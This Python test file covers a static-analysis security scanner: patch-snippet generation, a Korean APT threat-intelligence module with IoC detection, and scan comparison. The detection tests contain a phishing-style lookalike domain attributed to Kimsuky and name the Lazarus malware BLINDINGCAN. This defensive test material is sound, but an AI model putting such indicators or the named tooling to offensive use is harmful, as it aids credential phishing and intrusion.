        s = gen.get_snippet("ULTRA-SQLI-001")
        assert s is not None
        assert "before" in s
        assert "after" in s
        assert s["lang"] == "python"
        assert "cursor.execute" in s["after"]

    def test_get_snippet_pii_kr(self, gen):
        s = gen.get_snippet("ULTRA-PII-KR-001")
        assert s is not None
        assert "주민" in s["after"] or "mask" in s["after"].lower()

    def test_get_snippet_unknown(self, gen):
        s = gen.get_snippet("UNKNOWN-RULE-999")
        assert s is None

    def test_get_for_findings(self, gen):
        findings = [
            {"rule_id":"ULTRA-SQLI-001","severity":"CRITICAL",
             "filepath":"app.py","line":42},
            {"rule_id":"ULTRA-XSS-001","severity":"HIGH","filepath":"views.py"},
            {"rule_id":"UNKNOWN-999","severity":"LOW","filepath":"test.py"},
        ]
        results = gen.get_for_findings(findings)
        assert len(results) == 2  # UNKNOWN은 제외
        assert results[0]["rule_id"] == "ULTRA-SQLI-001"
        assert results[0]["has_patch"] is True

    def test_generate_pr_body(self, gen):
        findings = [
            {"rule_id":"ULTRA-SQLI-001","severity":"CRITICAL","filepath":"db.py","line":10},
        ]
        body = gen.generate_pr_body(findings)
        assert "NextSAST v7.1" in body
        assert "ULTRA-SQLI-001" in body
        assert "Before" in body
        assert "After" in body

    def test_generate_pr_body_empty(self, gen):
        body = gen.generate_pr_body([])
        assert "NextSAST" in body

    def test_detect_lang_python(self, gen):
        assert gen._detect_lang({"filepath":"app.py"}) == "python"
        assert gen._detect_lang({"filepath":"main.js"}) == "javascript"
        assert gen._detect_lang({"filepath":"main.tf"}) == "terraform"
        assert gen._detect_lang({"filepath":"App.java"}) == "java"

    def test_snippet_has_safe_code(self, gen):
        """안전 코드에 핵심 보안 패턴 포함"""
        sqli = gen.get_snippet("ULTRA-SQLI-001")
        assert "%s" in sqli["after"] or "?" in sqli["after"]  # 파라미터화
        cmd = gen.get_snippet("ULTRA-CMD-001")
        assert "shell=False" in cmd["after"]
        hardcode = gen.get_snippet("ULTRA-HARDCODE-001")
        assert "environ" in hardcode["after"]


# ══ KRAPTIntelligence 테스트 ══════════════════════════════════════════════════
class TestKRAPTIntelligence:

    @pytest.fixture
    def intel(self, tmp_path):
        from scanner.kr_apt_intel import KRAPTIntelligence
        return KRAPTIntelligence(db_path=str(tmp_path/"kr_apt.db"))

    def test_apt_profiles_count(self):
        from scanner.kr_apt_intel import APT_PROFILES
        assert len(APT_PROFILES) >= 5
        assert "Kimsuky" in APT_PROFILES
        assert "Lazarus" in APT_PROFILES
        assert "APT37"   in APT_PROFILES

    def test_profile_fields(self):
        from scanner.kr_apt_intel import APT_PROFILES
        for name, profile in APT_PROFILES.items():
            assert "aliases"    in profile, f"{name}: aliases 없음"
            assert "nation"     in profile, f"{name}: nation 없음"
            assert "mitre_id"   in profile, f"{name}: mitre_id 없음"
            assert "techniques" in profile, f"{name}: techniques 없음"
            assert "tools"      in profile, f"{name}: tools 없음"

    def test_ioc_patterns_valid_regex(self):
        from scanner.kr_apt_intel import IOC_PATTERNS
        import re
        for group, iocs in IOC_PATTERNS.items():
            for ioc_type, patterns in iocs.items():
                if isinstance(patterns, list):
                    for pat in patterns:
                        try:
                            re.compile(pat)
                        except re.error:
                            pytest.fail(f"{group}/{ioc_type}: 잘못된 패턴 {pat}")

    def test_techniques_count(self):
        from scanner.kr_apt_intel import KR_APT_TECHNIQUES
        assert len(KR_APT_TECHNIQUES) >= 8
        tids = list(KR_APT_TECHNIQUES.keys())
        assert any(t.startswith("T1566") for t in tids)  # Phishing
        assert any(t.startswith("T1486") for t in tids)  # Ransomware

    def test_scan_kimsuky_domain(self, intel):
        """Kimsuky IoC 도메인 탐지"""
        text = "Connection to naver_account.cf from 192.168.1.100"
        hits = intel.scan_for_iocs(text, source="test")
        assert any(h["apt_group"] == "Kimsuky" for h in hits)

    def test_scan_clean_text(self, intel):
        """정상 텍스트는 탐지 없음"""
        text = "Normal system log entry 2024-01-01"
        hits = intel.scan_for_iocs(text, source="test")
        assert len(hits) == 0

    def test_get_profile(self, intel):
        profile = intel.get_apt_profile("Lazarus")
        assert profile is not None
        assert "BLINDINGCAN" in profile.get("tools",[])

    def test_get_profile_unknown(self, intel):
        profile = intel.get_apt_profile("UnknownGroup999")
        assert profile is None

    def test_get_techniques_kimsuky(self, intel):
        techs = intel.get_techniques_for_group("Kimsuky")
        assert len(techs) >= 2
        tids = [t["technique_id"] for t in techs]
        assert any("T1566" in t for t in tids)

    def test_stats_empty(self, intel):
        s = intel.stats()
        assert "total_hits" in s
        assert "apt_groups" in s
        assert s["apt_groups"] >= 5
        assert "ioc_patterns" in s
        assert s["ioc_patterns"] >= 5

    def test_recent_hits_empty(self, intel):
        hits = intel.get_recent_hits()
        assert isinstance(hits, list)


# ══ scan_comparator 보완 테스트 ═══════════════════════════════════════════════
class TestScanComparatorExtended:

    def test_compare_vt(self):
        from scanner.scan_comparator import ScanComparator
        sc = ScanComparator()
        result = sc.compare_vt(
            {"summary":{"malicious":1}},
            {"summary":{"malicious":3}},
        )
        assert result["delta"] == 2
        assert result["status"] == "악화"

    def test_compare_vt_improved(self):
        from scanner.scan_comparator import ScanComparator
        sc = ScanComparator()
        result = sc.compare_vt(
            {"summary":{"malicious":5}},
            {"summary":{"malicious":2}},
        )
        assert result["delta"] == -3
        assert result["status"] == "개선"

    def test_compare_sigma(self):
        from scanner.scan_comparator import ScanComparator
        sc = ScanComparator()
        result = sc.compare_sigma(
            {"total_hits":3,"chains":[]},
            {"total_hits":7,"chains":[{"name":"APT"}]},
        )
        assert result["hit_delta"] == 4
        assert result["status"] == "악화"

    def test_compare_html_generation(self, tmp_path):
        from scanner.scan_comparator import generate_comparison_html
        prev = {"findings":[{"severity":"HIGH"},{"severity":"MEDIUM"}]}
        curr = {"findings":[{"severity":"CRITICAL"},{"severity":"HIGH"},{"severity":"HIGH"}]}
        out  = str(tmp_path/"compare.html")
        html = generate_comparison_html(prev, curr, output_path=out)
        assert os.path.exists(out)
        assert "NextSAST" in html
        assert "스캔 비교" in html
